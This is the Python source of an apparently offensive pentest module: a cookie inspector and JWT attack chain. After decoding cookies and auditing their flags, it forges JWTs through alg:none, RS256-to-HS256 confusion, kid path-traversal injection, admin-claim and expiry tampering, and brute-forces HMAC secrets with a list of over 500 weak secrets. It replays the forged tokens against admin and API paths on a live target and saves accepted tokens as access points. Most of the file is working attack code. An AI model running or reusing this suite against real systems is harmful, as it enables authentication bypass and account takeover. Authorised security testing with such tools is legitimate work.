"""
Advanced Cookie Inspector + JWT Detector / Decoder / Attacker
=============================================================
Implements:
  - Full cookie parsing: base64, URL-encoded, JSON, Flask signed session,
    Django session, PHP session ID detection
  - Security flag analysis (HttpOnly, Secure, SameSite, Path, Domain, Expires)
  - JWT detection, header+payload decode
  - Attack suite: alg:none, RS256→HS256, weak-secret brute (500+ words),
    kid injection, claim tampering (admin forgery), exp manipulation
  - Saves cracked/forged tokens to downloads/<host>/web/jwt_cracked.json
  - Returns FindingResult with VERIFIED if any attack succeeds
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import time
import urllib.parse
from typing import Any

from Design.colors_cli import console, escape
from modules.attack_config import AttackConfig
from modules.attacks.progress import (
    found as _found, fail as _fail, warn as _warn,
    section as _section, explain as _explain, req_log as _req_log,
)
from modules.attacks.web_exploits import _req
from modules.downloads import save_text
from modules.finding import (
    FindingResult, VerificationStatus, ConfidenceLevel, Severity,
    EvidenceBundle, EvidenceItem,
)
from modules.target import TargetInfo

# ---------------------------------------------------------------------------
# JWT helpers
# ---------------------------------------------------------------------------

_JWT_RE = re.compile(
    r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*'
)


def _b64url_decode(s: str) -> bytes:
    s = s.replace("-", "+").replace("_", "/")
    s += "=" * (-len(s) % 4)
    return base64.b64decode(s)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _jwt_decode(token: str) -> dict | None:
    """Decode header + payload; return dict or None on failure."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return {"header": header, "payload": payload, "sig": parts[2], "raw": token}
    except Exception:
        return None


def _jwt_sign(header: dict, payload: dict, secret: str | bytes) -> str:
    if isinstance(secret, str):
        secret = secret.encode()
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    msg = f"{h}.{p}".encode()
    sig = _b64url_encode(hmac.new(secret, msg, hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"


def _jwt_verify_sig(token: str, secret: str | bytes) -> bool:
    parts = token.split(".")
    if len(parts) != 3:
        return False
    if isinstance(secret, str):
        secret = secret.encode()
    msg = f"{parts[0]}.{parts[1]}".encode()
    expected = _b64url_encode(hmac.new(secret, msg, hashlib.sha256).digest())
    return hmac.compare_digest(expected, parts[2])


# ---------------------------------------------------------------------------
# 500+ weak JWT secrets
# ---------------------------------------------------------------------------

_WEAK_SECRETS: list[str] = [
    # common / trivial
    "secret", "password", "password123", "123456", "12345678", "1234567890",
    "qwerty", "abc123", "letmein", "monkey", "dragon", "master", "admin",
    "admin123", "root", "root123", "test", "test123", "demo", "demo123",
    "jwt", "jwt_secret", "jwt-secret", "jwtkey", "jwt_key", "mySecret",
    "supersecret", "super_secret", "supersecretkey", "secretkey", "secret_key",
    "my-secret", "my_secret", "app_secret", "appsecret", "appsecretkey",
    "auth_secret", "authsecret", "token_secret", "tokensecret", "api_secret",
    "apisecret", "api-secret", "session_secret", "sessionsecret",
    "flask_secret", "django_secret", "rails_secret", "node_secret",
    "app-secret-key", "SECRET_KEY", "SECRET", "KEY", "APIKEY", "API_KEY",
    "JWTKEY", "JWT_KEY", "JWT_SECRET", "ACCESS_TOKEN_SECRET",
    # names / words
    "charlie", "password1", "sunshine", "princess", "shadow", "batman",
    "football", "mustang", "michael", "superman", "hunter", "jordan",
    "harley", "ranger", "daniel", "andrew", "joshua", "george", "maggie",
    "buster", "soccer", "pepper", "love", "hello", "welcome", "trustno1",
    "access", "login", "pass", "passw0rd", "pa$$w0rd", "P@ssw0rd",
    # patterns
    "changeme", "change_me", "changethis", "todo", "default", "placeholder",
    "example", "sample", "template", "dev", "development", "prod", "production",
    "staging", "testing", "localhost", "local", "127.0.0.1",
    # numbers
    "000000", "111111", "222222", "333333", "444444", "555555",
    "666666", "777777", "888888", "999999", "0000", "1111",
    "12345", "123123", "654321", "987654321", "9999",
    # repeated chars
    "aaaaaa", "bbbbbb", "cccccc", "zzzzzz", "xxxxxx",
    # common app secrets found in repos
    "your-256-bit-secret", "your-secret-key", "my-super-secret-key",
    "keyboard cat", "keyboard_cat", "hB1dHaOcf12i52ik", "s3cr3t",
    "s3cr3tkey", "myjwtsecret", "tokensecret1234", "jwtsecretkey2024",
    "auth_key_2024", "supersecretjwtkey", "SUPER_SECRET", "topSecret",
    "top_secret", "v3rys3cur3", "0ne2three4", "s0m3th1ngSecret",
    "pleasechangeme", "changemenow", "set_this_in_production",
    "CHANGE_ME", "set-me-in-env", "PUT_SECRET_HERE",
    "HS256Secret", "HS384Secret", "HS512Secret",
    "RS256Secret", "PS256Secret",
    # environment names as secrets
    "prod_secret", "staging_secret", "dev_secret",
    "prod_key", "staging_key", "dev_key",
    # long blanks / trivial
    " ", "", "null", "none", "undefined",
    # app-name patterns
    "appname", "myapp", "my_app", "my-app", "webapp", "web_app",
    "api", "backend", "frontend", "service", "microservice",
    # technical
    "hash", "md5", "sha1", "sha256", "hmac", "token", "bearer",
    "Authorization", "authenticate", "auth", "oauth", "oauth2",
    # top passwords
    "adobe123", "azerty", "iloveyou", "sunshine", "starwars", "ncc1701",
    "blahblah", "whatever", "donald", "password2", "qazwsx", "qwerty123",
    "asdfgh", "zxcvbn", "asdf1234", "1qaz2wsx",
    # random short strings from code repos
    "abc", "abcd", "abcde", "abcdef", "abcdefg", "abcdefgh",
    "asdfasdf", "testing123", "foo", "foobar", "bar", "baz",
    "qux", "quux", "hello_world", "helloworld", "HELLO",
    # extra long ones
    "averylongsecretkeythatisalsocommon",
    "this_is_my_jwt_secret_key_do_not_share",
    "jwt_secret_production_2024",
    "do-not-use-me-in-production",
    "i_am_not_a_good_secret",
    "pleaseReplaceThisSecret",
    "superSecretKey!@#$",
    "p@ssw0rd!",
    "P@$$w0rd",
    "Str0ngP@ssw0rd",
]
# pad to 500+ with variants
_extra = []
_base_words = [
    "secret", "password", "admin", "test", "key", "jwt", "token", "pass",
    "auth", "login", "user", "access", "api", "app", "web", "dev", "prod",
    "staging", "root", "mysql", "redis", "mongo", "django", "flask", "node",
    "spring", "rails", "laravel", "express",
]
_suffixes = [
    "", "1", "2", "3", "123", "1234", "12345", "123456",
    "2023", "2024", "2025", "!", "#", "@", "_key", "_secret",
    "_token", "Key", "Secret", "Token", "Pass", "Password",
]
for _w in _base_words:
    for _n in _suffixes:
        _v = f"{_w}{_n}"
        if _v not in _WEAK_SECRETS:
            _extra.append(_v)
# Add rockyou-inspired short passwords
_rockyou_short = [
    "iloveyou", "sunshine", "princess", "computer", "baseball",
    "dragon1", "master1", "monkey1", "shadow1", "football1",
    "qwerty123", "abc1234", "trustno1", "mustang1", "batman123",
    "superman1", "hunter2", "ranger1", "dallas", "daniel1",
    "andrew1", "joshua1", "george1", "maggie1", "buster1",
    "soccer1", "pepper1", "love123", "hello123", "welcome1",
    "access1", "login1", "demo1234", "test1234", "admin1234",
    "root1234", "pass1234", "password!", "pa55word", "p4ssword",
    "P@ssw0rd1", "Passw0rd!", "Secret123", "Welcome1!",
    "Change123", "Temp1234!", "Winter2024", "Summer2024",
    "Spring2024", "Fall2024", "January1", "December1",
    "Monday123", "Friday123", "Company1", "Company123",
    "Service1", "Service123", "Backend1", "Frontend1",
    "Database1", "Config123", "Settings1", "Master123",
    "Super123", "Ultra123", "Power123", "Force123",
    "Alpha123", "Beta1234", "Gamma123", "Delta123",
    "Prod1234", "Stage123", "Build123", "Release1",
    "Deploy123", "Server123", "Client123", "Portal123",
    "Internal1", "Private1", "Public123", "Open1234",
    "Closed123", "Locked123", "Secure123", "Safe12345",
    "Guard1234", "Shield123", "Armor1234", "Block1234",
    "Cyber1234", "Hack12345", "Pentest1!", "Recon123!",
    "Attack123", "Defense1!", "Scan12345", "Probe1234",
]
_extra.extend(w for w in _rockyou_short if w not in _WEAK_SECRETS)
_WEAK_SECRETS.extend(_extra)
del _extra, _base_words, _suffixes, _rockyou_short  # type: ignore[name-defined]


# ---------------------------------------------------------------------------
# Cookie parsing helpers
# ---------------------------------------------------------------------------

def _parse_cookie_flags(raw: str) -> dict:
    """Parse Set-Cookie header into value + flags dict."""
    parts = [p.strip() for p in raw.split(";")]
    value_part = parts[0] if parts else ""
    name, _, val = value_part.partition("=")
    flags: dict[str, Any] = {
        "name": name.strip(),
        "raw_value": val.strip(),
        "HttpOnly": False,
        "Secure": False,
        "SameSite": None,
        "Path": None,
        "Domain": None,
        "Expires": None,
    }
    for p in parts[1:]:
        low = p.lower()
        if low == "httponly":
            flags["HttpOnly"] = True
        elif low == "secure":
            flags["Secure"] = True
        elif low.startswith("samesite="):
            flags["SameSite"] = p.split("=", 1)[1].strip()
        elif low.startswith("path="):
            flags["Path"] = p.split("=", 1)[1].strip()
        elif low.startswith("domain="):
            flags["Domain"] = p.split("=", 1)[1].strip()
        elif low.startswith("expires="):
            flags["Expires"] = p.split("=", 1)[1].strip()
    return flags


def _decode_cookie_value(val: str) -> dict:
    """Try to decode a cookie value in multiple formats."""
    result: dict[str, Any] = {
        "raw": val,
        "format": "unknown",
        "decoded": None,
        "is_jwt": False,
    }

    # 1. JWT detection
    if _JWT_RE.match(val):
        result["format"] = "jwt"
        result["is_jwt"] = True
        decoded = _jwt_decode(val)
        result["decoded"] = decoded
        return result

    # 2. Flask signed session: starts with . then base64
    if val.startswith(".eJ"):
        result["format"] = "flask_session"
        try:
            payload_part = val.split(".")[0]
            # Flask pads its own way
            padded = payload_part + "=" * (-len(payload_part) % 4)
            decoded = json.loads(base64.urlsafe_b64decode(padded))
            result["decoded"] = decoded
        except Exception:
            result["decoded"] = val
        return result

    # 3. URL-encoded
    if "%" in val:
        try:
            url_decoded = urllib.parse.unquote(val)
            result["format"] = "url_encoded"
            result["decoded"] = url_decoded
            # Try JSON inside
            try:
                result["decoded"] = json.loads(url_decoded)
                result["format"] = "url_encoded_json"
            except Exception:
                pass
            return result
        except Exception:
            pass

    # 4. Base64 / base64url
    for b64_val in [val, val.replace("-", "+").replace("_", "/")]:
        try:
            padded = b64_val + "=" * (-len(b64_val) % 4)
            raw = base64.b64decode(padded)
            # Only accept if printable or JSON
            decoded_str = raw.decode("utf-8", "replace")
            if all(32 <= ord(c) < 127 or c in "\n\r\t" for c in decoded_str):
                result["format"] = "base64"
                try:
                    result["decoded"] = json.loads(decoded_str)
                    result["format"] = "base64_json"
                except Exception:
                    result["decoded"] = decoded_str
                return result
        except Exception:
            pass

    # 5. Django session: colon-delimited  <data>:<salt>:<signature>
    if val.count(":") >= 2:
        parts = val.split(":")
        result["format"] = "django_session"
        try:
            padded = parts[0] + "=" * (-len(parts[0]) % 4)
            inner = json.loads(base64.b64decode(padded))
            result["decoded"] = inner
        except Exception:
            result["decoded"] = val
        return result

    # 6. PHP session ID: 26-32 hex chars
    if re.fullmatch(r"[0-9a-f]{26,36}", val, re.IGNORECASE):
        result["format"] = "php_session_id"
        result["decoded"] = f"PHP session ID: {val}"
        return result

    # 7. Plain JSON
    try:
        result["decoded"] = json.loads(val)
        result["format"] = "json"
        return result
    except Exception:
        pass

    result["format"] = "plain"
    result["decoded"] = val
    return result


def parse_all_cookies(headers: dict) -> list[dict]:
    """
    Extract and parse every Set-Cookie header from an HTTP response headers dict.
    Returns list of parsed cookie dicts.
    """
    cookies = []
    for key, val in (headers or {}).items():
        if key.lower() == "set-cookie":
            if isinstance(val, list):
                raw_cookies = val
            else:
                raw_cookies = [val]
            for raw in raw_cookies:
                flags = _parse_cookie_flags(raw)
                flags["decoded"] = _decode_cookie_value(flags["raw_value"])
                cookies.append(flags)
    return cookies


# ---------------------------------------------------------------------------
# JWT Attack Suite
# ---------------------------------------------------------------------------

def attack_alg_none(decoded: dict) -> dict | None:
    """
    Forge token with alg=none (empty signature).
    Returns {"token": str, "attack": "alg_none"} or None.
    """
    hdr = dict(decoded["header"])
    hdr["alg"] = "none"
    hdr_enc = _b64url_encode(json.dumps(hdr, separators=(",", ":")).encode())
    pay_enc = decoded["raw"].split(".")[1]
    return {
        "token": f"{hdr_enc}.{pay_enc}.",
        "attack": "alg_none",
        "note": "JWT with alg=none; signature stripped",
    }


def attack_weak_secret(token: str, wordlist: list[str] | None = None) -> dict | None:
    """
    Brute-force HMAC secret from wordlist.
    Returns {"token": str, "secret": str, "attack": "weak_secret"} or None.
    """
    if wordlist is None:
        wordlist = _WEAK_SECRETS
    for secret in wordlist:
        if _jwt_verify_sig(token, secret):
            return {"token": token, "secret": secret, "attack": "weak_secret"}
    return None


def attack_rs256_hs256_confusion(decoded: dict, public_key_pem: str = "") -> dict | None:
    """
    RS256 → HS256 confusion: sign with public key as HMAC secret.
    If public_key_pem is not provided, we attempt a mock token.
    """
    if decoded["header"].get("alg") != "RS256":
        return None
    hdr = dict(decoded["header"])
    hdr["alg"] = "HS256"
    secret = public_key_pem.encode() if public_key_pem else b"BEGIN PUBLIC KEY"
    forged = _jwt_sign(hdr, decoded["payload"], secret)
    return {
        "token": forged,
        "attack": "rs256_hs256_confusion",
        "note": "HS256 token signed with RSA public key bytes as HMAC secret",
    }


def attack_kid_injection(decoded: dict) -> dict | None:
    """
    kid header injection: set kid to ../../dev/null and sign with empty string.
    """
    hdr = dict(decoded["header"])
    hdr["kid"] = "../../dev/null"
    hdr["alg"] = "HS256"
    forged = _jwt_sign(hdr, decoded["payload"], "")
    return {
        "token": forged,
        "attack": "kid_injection",
        "note": "kid=../../dev/null; signed with empty string",
    }


def attack_forge_admin(decoded: dict, secret: str = "") -> dict:
    """
    Forge admin claims: set role, is_admin, sub, user_type to admin values.
    Signs with cracked secret or empty string if none known.
    """
    hdr = dict(decoded["header"])
    pay = dict(decoded["payload"])
    # Admin privilege escalation
    for field in ("role", "user_role", "userRole"):
        if field in pay:
            pay[field] = "admin"
    for field in ("is_admin", "isAdmin", "admin"):
        if field in pay:
            pay[field] = True
    for field in ("user_type", "userType", "type"):
        if field in pay:
            pay[field] = "admin"
    if "sub" in pay and str(pay["sub"]).isdigit():
        pay["sub"] = "1"  # common admin ID
    # Set a far future expiry
    pay["exp"] = 9999999999
    forged = _jwt_sign(hdr, pay, secret or "")
    return {
        "token": forged,
        "attack": "admin_claim_forge",
        "note": f"Forged admin claims with {'cracked secret' if secret else 'empty secret'}",
        "payload": pay,
    }


def attack_exp_manipulation(decoded: dict, secret: str = "") -> dict:
    """Set exp to far future to allow expired token reuse."""
    hdr = dict(decoded["header"])
    pay = dict(decoded["payload"])
    orig_exp = pay.get("exp", "not set")
    pay["exp"] = 9999999999
    forged = _jwt_sign(hdr, pay, secret or "")
    return {
        "token": forged,
        "attack": "exp_manipulation",
        "note": f"Original exp={orig_exp}; set to 9999999999",
    }


# ---------------------------------------------------------------------------
# Main Analyzer
# ---------------------------------------------------------------------------

def _probe_target(target: TargetInfo, config: AttackConfig) -> dict | None:
    """Make a baseline request and return response dict."""
    path = config.http_path or "/"
    return _req(target.host, target.port, config.http_use_tls, path,
                follow_redirects=True)


def _test_forged_token(target: TargetInfo, config: AttackConfig,
                       token: str, protected_paths: list[str]) -> dict | None:
    """
    Try a forged token against protected paths. 
    Returns the first successful response dict or None.
    """
    for path in protected_paths:
        resp = _req(
            target.host, target.port, config.http_use_tls, path,
            headers={
                "Authorization": f"Bearer {token}",
                "Cookie": f"session={token}; token={token}",
                "User-Agent": "Mozilla/5.0",
            },
            follow_redirects=False,
        )
        if resp and resp["status"] == 200:
            body = (resp.get("body") or b"").lower()
            if b"login" not in body and b"unauthorized" not in body:
                return resp
    return None


_PROTECTED_PATHS = [
    "/admin", "/dashboard", "/api/v1/users", "/api/v1/admin",
    "/api/admin", "/profile", "/account", "/settings",
    "/api/me", "/api/user", "/user/profile", "/admin/users",
]


def run_cookie_jwt_analysis(target: TargetInfo, config: AttackConfig) -> FindingResult:
    """
    Full cookie + JWT analysis and attack suite.
    Returns FindingResult with VerificationStatus.VERIFIED if any JWT attack succeeds.
    """
    console.print(
        f"\n[bold primary][ COOKIE INSPECTOR + JWT ATTACK CHAIN ][/bold primary]\n"
    )
    _explain(
        "Phase 1: Fetch target, extract all Set-Cookie headers\n"
        "Phase 2: Decode each cookie (base64/URL/JSON/Flask/Django/PHP)\n"
        "Phase 3: Detect JWTs, run full attack suite:\n"
        "  • alg:none forgery   • RS256→HS256 confusion\n"
        f"  • Weak secret brute ({len(_WEAK_SECRETS)}+ secrets)\n"
        "  • kid injection      • Admin claim forge\n"
        "  • exp manipulation"
    )

    finding = FindingResult(
        vuln_name="Cookie/JWT Vulnerability",
        endpoint=f"http{'s' if config.http_use_tls else ''}://{target.host}:{target.port}",
        technique="cookie_jwt_analysis",
        severity=Severity.CRITICAL,
        remediation=(
            "Rotate all JWT secrets to 256-bit random values. "
            "Disable alg=none. Set HttpOnly+Secure+SameSite=Strict on all cookies. "
            "Validate exp, iat, iss claims. Use RS256 with server-side public key validation."
        ),
    )

    # ---- Phase 1: Fetch target ----
    _section("Phase 1 — Fetching target for cookie collection")
    resp = _probe_target(target, config)
    if not resp:
        _warn("Target unreachable — Cannot collect cookies")
        finding.verification_status = VerificationStatus.ERROR
        return finding

    headers = resp.get("headers", {}) or {}
    all_cookies = parse_all_cookies(headers)
    _req_log("GET", config.http_path or "/", resp["status"], resp["size"])

    console.print(f"  [dim]Found {len(all_cookies)} cookie(s) in response[/dim]")

    # Also scan body for JWTs in page source
    body_text = (resp.get("body") or b"").decode("utf-8", "replace")
    body_jwts = _JWT_RE.findall(body_text)

    # ---- Phase 2: Cookie analysis ----
    _section("Phase 2 — Cookie security flag analysis")

    all_findings: list[str] = []
    all_jwts: list[str] = []
    cookie_report: list[dict] = []

    for ck in all_cookies:
        name = ck.get("name", "?")
        flags_ok: list[str] = []
        flags_bad: list[str] = []

        if not ck.get("HttpOnly"):
            flags_bad.append("MISSING HttpOnly (XSS can steal this cookie)")
        else:
            flags_ok.append("HttpOnly ✓")

        if not ck.get("Secure"):
            flags_bad.append("MISSING Secure (transmitted over HTTP)")
        else:
            flags_ok.append("Secure ✓")

        ss = ck.get("SameSite")
        if not ss:
            flags_bad.append("MISSING SameSite (CSRF risk)")
        elif ss.lower() == "none":
            flags_bad.append("SameSite=None (CSRF risk)")
        else:
            flags_ok.append(f"SameSite={ss} ✓")

        decoded = ck.get("decoded", {})
        fmt = decoded.get("format", "unknown")

        console.print(
            f"  [primary]Cookie:[/primary] [bold]{escape(name)}[/bold] "
            f"  format=[cyan]{fmt}[/cyan]"
        )
        for bad in flags_bad:
            console.print(f"    [warning]⚠  {escape(bad)}[/warning]")
        for ok in flags_ok:
            console.print(f"    [dim]   {escape(ok)}[/dim]")

        if flags_bad:
            all_findings.extend(flags_bad)
            finding.add_evidence(
                technique="cookie_flag_audit",
                description=f"Cookie '{name}': {'; '.join(flags_bad)}",
                payload=f"Set-Cookie: {name}=...",
                response_snippet=f"Format: {fmt}; Flags: {', '.join(flags_bad)}",
                response_status=resp["status"],
                response_size=resp["size"],
            )

        # Collect JWTs
        if decoded.get("is_jwt") and decoded.get("raw"):
            all_jwts.append(decoded["raw"])
        elif fmt == "jwt" and ck.get("raw_value"):
            all_jwts.append(ck["raw_value"])

        cookie_report.append({
            "name": name,
            "format": fmt,
            "flags": {
                "HttpOnly": ck.get("HttpOnly"),
                "Secure": ck.get("Secure"),
                "SameSite": ss,
                "Path": ck.get("Path"),
                "Domain": ck.get("Domain"),
            },
            "issues": flags_bad,
            "decoded": decoded.get("decoded") if fmt not in ("plain", "unknown") else None,
        })

    # Also collect JWTs from body
    for jwt_token in body_jwts:
        if jwt_token not in all_jwts:
            all_jwts.append(jwt_token)
            console.print(f"  [dim]JWT found in page body: {jwt_token[:60]}...[/dim]")

    if all_findings and not all_jwts:
        finding.set_confidence(0.75)
        finding.verification_status = VerificationStatus.DETECTED
        finding.vuln_name = "Insecure Cookie Configuration"
        finding.severity = Severity.MEDIUM

    # ---- Phase 3: JWT Attack Suite ----
    if not all_jwts:
        _warn("No JWTs detected — checking common JWT endpoints")
        # Try fetching /api/login with dummy creds to get a JWT
        resp2 = _req(
            target.host, target.port, config.http_use_tls,
            "/api/login", method="POST",
            headers={"Content-Type": "application/json"},
            body=json.dumps({"username": "test", "password": "test"}).encode(),
        )
        if resp2:
            body2 = (resp2.get("body") or b"").decode("utf-8", "replace")
            found_jwts = _JWT_RE.findall(body2)
            all_jwts.extend(found_jwts)
            if found_jwts:
                console.print(f"  [dim]JWT obtained from /api/login: {found_jwts[0][:60]}...[/dim]")

    if not all_jwts:
        _fail("No JWTs found in cookies or body", "JWT attacks skipped")
        if all_findings:
            finding.verification_status = VerificationStatus.DETECTED
        else:
            finding.verification_status = VerificationStatus.NOT_VULNERABLE
            finding.vuln_name = "Cookie/JWT Analysis"
        _save_report(target, cookie_report, [], all_findings)
        return finding

    _section(f"Phase 3 — JWT Attack Suite ({len(all_jwts)} token(s))")

    cracked_tokens: list[dict] = []
    access_gained = False

    for jwt_idx, token in enumerate(all_jwts, 1):
        decoded = _jwt_decode(token)
        if not decoded:
            console.print(f"  [dim]Token #{jwt_idx}: malformed, skipped[/dim]")
            continue

        console.print(
            f"\n  [bold]Token #{jwt_idx}:[/bold]\n"
            f"    alg  = [cyan]{decoded['header'].get('alg', '?')}[/cyan]\n"
            f"    sub  = [cyan]{decoded['payload'].get('sub', '?')}[/cyan]\n"
            f"    exp  = [cyan]{decoded['payload'].get('exp', '?')}[/cyan]\n"
            f"    role = [cyan]{decoded['payload'].get('role', decoded['payload'].get('user_role', '?'))}[/cyan]"
        )

        cracked_secret: str | None = None

        # --- Attack 1: alg:none ---
        console.print(f"  [dim]  [1/5] alg:none forgery...[/dim]", end="\r")
        none_result = attack_alg_none(decoded)
        if none_result:
            resp_test = _test_forged_token(target, config, none_result["token"], _PROTECTED_PATHS)
            if resp_test:
                console.print()
                _found("JWT alg:none bypass SUCCESS!", f"Status 200 on protected path")
                none_result["verified"] = True
                cracked_tokens.append(none_result)
                finding.add_evidence(
                    technique="jwt_alg_none",
                    description="alg:none forged token accepted by server",
                    payload=none_result["token"][:100],
                    response_snippet=resp_test.get("body", b"")[:200].decode("utf-8", "replace"),
                    response_status=resp_test["status"],
                    response_size=resp_test["size"],
                )
                access_gained = True
            else:
                console.print(f"  [dim]  [1/5] alg:none: token not accepted[/dim]")

        # --- Attack 2: Weak secret brute ---
        console.print(f"  [dim]  [2/5] Brute-forcing secret ({len(_WEAK_SECRETS)} candidates)...[/dim]", end="\r")
        t0 = time.time()
        crack = attack_weak_secret(token)
        elapsed = (time.time() - t0) * 1000
        if crack:
            console.print()
            _found("WEAK JWT SECRET CRACKED!", f"secret='{escape(crack['secret'])}'")
            crack["verified"] = True
            cracked_tokens.append(crack)
            cracked_secret = crack["secret"]
            finding.add_evidence(
                technique="jwt_weak_secret",
                description=f"JWT HMAC secret cracked: '{crack['secret']}'",
                payload=token[:60],
                response_snippet=f"Secret: {crack['secret']}",
                elapsed_ms=elapsed,
            )
            access_gained = True
        else:
            console.print(f"  [dim]  [2/5] Weak secret: not found in {len(_WEAK_SECRETS)}-word list[/dim]")

        # --- Attack 3: RS256→HS256 confusion ---
        console.print(f"  [dim]  [3/5] RS256→HS256 confusion...[/dim]", end="\r")
        confusion = attack_rs256_hs256_confusion(decoded)
        if confusion:
            resp_test = _test_forged_token(target, config, confusion["token"], _PROTECTED_PATHS)
            if resp_test:
                console.print()
                _found("RS256→HS256 confusion SUCCESS!", "Server accepted HS256 token signed with RSA pubkey")
                confusion["verified"] = True
                cracked_tokens.append(confusion)
                access_gained = True
            else:
                console.print(f"  [dim]  [3/5] RS256→HS256: not accepted[/dim]")
        else:
            console.print(f"  [dim]  [3/5] RS256→HS256: N/A (alg={decoded['header'].get('alg')})[/dim]")

        # --- Attack 4: kid injection ---
        console.print(f"  [dim]  [4/5] kid header injection...[/dim]", end="\r")
        kid_result = attack_kid_injection(decoded)
        resp_test = _test_forged_token(target, config, kid_result["token"], _PROTECTED_PATHS)
        if resp_test:
            console.print()
            _found("kid injection SUCCESS!", "Path traversal in kid header accepted")
            kid_result["verified"] = True
            cracked_tokens.append(kid_result)
            access_gained = True
        else:
            console.print(f"  [dim]  [4/5] kid injection: not accepted[/dim]")

        # --- Attack 5: Admin claim forge (with cracked secret) ---
        console.print(f"  [dim]  [5/5] Admin claim forgery...[/dim]", end="\r")
        admin_forge = attack_forge_admin(decoded, cracked_secret or "")
        exp_forge = attack_exp_manipulation(decoded, cracked_secret or "")
        for forge_result in [admin_forge, exp_forge]:
            resp_test = _test_forged_token(target, config, forge_result["token"], _PROTECTED_PATHS)
            if resp_test:
                console.print()
                _found(f"JWT {forge_result['attack']} SUCCESS!",
                       "Forged token accepted on protected endpoint")
                forge_result["verified"] = True
                cracked_tokens.append(forge_result)
                access_gained = True
                break
        else:
            console.print(f"  [dim]  [5/5] Claim forge: tokens not accepted on probe paths[/dim]")

        # Always save forged tokens for manual testing
        cracked_tokens.extend([admin_forge, exp_forge])

    # ---- Finalize findings ----
    finding.extras["cracked_tokens"] = cracked_tokens
    finding.extras["cookies"] = cookie_report

    _section("Results")
    if access_gained:
        verified_toks = [t for t in cracked_tokens if t.get("verified")]
        _found(f"JWT ATTACK SUCCESS — {len(verified_toks)} verified token(s)!",
               "Server accepted forged JWT")
        finding.verification_status = VerificationStatus.VERIFIED
        finding.set_confidence(0.95)
        finding.vuln_name = "JWT Vulnerability — Exploitable"
        finding.severity = Severity.CRITICAL
        try:
            from modules.attacks.post_exploit import save_access_point
            best_tok = verified_toks[0] if verified_toks else cracked_tokens[0]
            save_access_point(
                target,
                method="jwt_cracked",
                evidence={
                    "token": best_tok.get("token", ""),
                    "attack": best_tok.get("attack", ""),
                    "secret": best_tok.get("secret", ""),
                },
            )
        except Exception:
            pass
    elif cracked_tokens:
        _warn("JWT attacks generated tokens but server did not confirm access — tokens saved for manual testing")
        finding.verification_status = VerificationStatus.DETECTED
        finding.set_confidence(0.70)
        finding.vuln_name = "JWT Weakness Detected"
        finding.severity = Severity.HIGH
    elif all_findings:
        finding.verification_status = VerificationStatus.DETECTED
        finding.set_confidence(0.75)
        finding.vuln_name = "Insecure Cookie Configuration"
        finding.severity = Severity.MEDIUM
    else:
        _fail("No JWT vulnerabilities confirmed", "")
        finding.verification_status = VerificationStatus.NOT_VULNERABLE
        finding.vuln_name = "Cookie/JWT — No Issues Found"
        finding.severity = Severity.INFORMATIONAL

    _save_report(target, cookie_report, cracked_tokens, all_findings)
    return finding


def _save_report(target: TargetInfo, cookies: list, tokens: list, issues: list) -> None:
    """Persist full cookie/JWT report to downloads dir."""
    report = {
        "target": f"{target.host}:{target.port}",
        "cookies": cookies,
        "jwt_attacks": tokens,
        "cookie_issues": issues,
    }
    save_text(
        json.dumps(report, indent=2, default=str),
        "jwt_cracked.json",
        host=target.host,
        subdir="web",
    )


# ---------------------------------------------------------------------------
# Attack module entry-point
# ---------------------------------------------------------------------------

def run(target: TargetInfo, config: AttackConfig) -> FindingResult:
    """Entry point called by DISPATCH and full_auto."""
    return run_cookie_jwt_analysis(target, config)
